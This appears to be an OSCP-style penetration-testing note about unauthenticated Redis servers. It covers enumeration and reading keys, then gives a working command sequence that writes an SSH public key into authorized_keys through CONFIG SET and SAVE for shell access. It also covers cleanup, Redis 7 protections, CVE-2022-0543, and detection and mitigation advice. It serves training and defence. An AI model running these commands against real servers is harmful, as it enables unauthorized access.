---
lang: en
title: "Redis: an open port that writes files"
date: 2026-12-27 12:10:00 +0100
categories: [OSCP Notes, Services]
tags: [oscp, redis, database, linux]
description: "Read the keys without breaking the application, understand the file-writing trick, and know why Redis 7 stops it."
---

## When to use this

When port 6379 is open, or reachable from a machine you already hold. Redis is a fast in-memory database, often installed without a password because "it only listens internally".

## Quick commands

```bash
redis-cli -h 10.10.10.10 ping
redis-cli -h 10.10.10.10 INFO server
redis-cli -h 10.10.10.10 INFO keyspace
redis-cli -h 10.10.10.10 --scan | head -50
```

`PONG` means access is open. `NOAUTH` means a password is required: look for it in the application's configuration, or in `redis.conf`.

## How it works

### First, read

This is often enough: sessions, tokens, waiting jobs. The command depends on the type of the key, given by `TYPE <key>`:

| Type | Command |
|---|---|
| string | `GET <key>` |
| hash | `HGETALL <key>` |
| list | `LRANGE <key> 0 -1` |
| set | `SMEMBERS <key>` |
| zset | `ZRANGE <key> 0 -1 WITHSCORES` |

### Then, write

Redis saves its memory to a file. Its folder and name can be changed while it runs, so whoever controls Redis writes a file **with the rights of the Redis account**. Note the original values first:

```bash
redis-cli -h 10.10.10.10 CONFIG GET dir
redis-cli -h 10.10.10.10 CONFIG GET dbfilename
```

Example with an SSH key, if the account has a home directory with an `.ssh` folder and a shell:

```bash
ssh-keygen -t ed25519 -f redis_key -N ''
(printf '\n\n'; cat redis_key.pub; printf '\n\n') | redis-cli -h 10.10.10.10 -x SET note_key
redis-cli -h 10.10.10.10 CONFIG SET dir /var/lib/redis/.ssh
redis-cli -h 10.10.10.10 CONFIG SET dbfilename authorized_keys
redis-cli -h 10.10.10.10 SAVE
ssh -i redis_key redis@10.10.10.10
```

The file contains binary data around your text. SSH ignores the lines it does not understand, hence the empty lines around the key. PHP does the same, which makes a web root another possible target.

Then put everything back:

```bash
redis-cli -h 10.10.10.10 DEL note_key
redis-cli -h 10.10.10.10 CONFIG SET dir /var/lib/redis
redis-cli -h 10.10.10.10 CONFIG SET dbfilename dump.rdb
```

### Why it often fails today

| Protection | Since | Effect |
|---|---|---|
| protected mode | 3.2 | without a password, only answers locally |
| dedicated account, isolated service | recent packages | cannot write outside its folder |
| `enable-protected-configs no` | 7.0 | `dir` and `dbfilename` can no longer be changed |
| `enable-module-command no` | 7.0 | modules can no longer be loaded |

A separate case: CVE-2022-0543 gives command execution through Lua. It comes from the **Debian and Ubuntu packages**, not from Redis itself, so the Redis version number alone does not tell you whether a server is affected.

## Common mistakes

- **`FLUSHALL` before writing.** Often seen in guides, it erases the application's whole database. Never do it on a system that is not yours.
- **`KEYS *` on a large database.** It blocks the server while it runs. `--scan` does not.
- **Reading only database 0.** `INFO keyspace` shows the others: add `-n 1`.
- **Expecting root.** Redis usually runs under its own account.

## Detection and mitigation

- Listen on `127.0.0.1` or a dedicated network, and filter the port.
- Set a password and, from version 6, limited accounts (ACL) that cannot use `CONFIG`, `MODULE` or `SAVE`.
- Keep the 7.0 defaults, and do not run the service as root.
- Watch for `CONFIG SET dir` commands, and for files created by the Redis account outside its folder.

## References

- [Redis security](https://redis.io/docs/latest/operate/oss_and_stack/management/security/)
- [Debian: CVE-2022-0543](https://security-tracker.debian.org/tracker/CVE-2022-0543)
- [MITRE ATT&CK T1190: Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/)
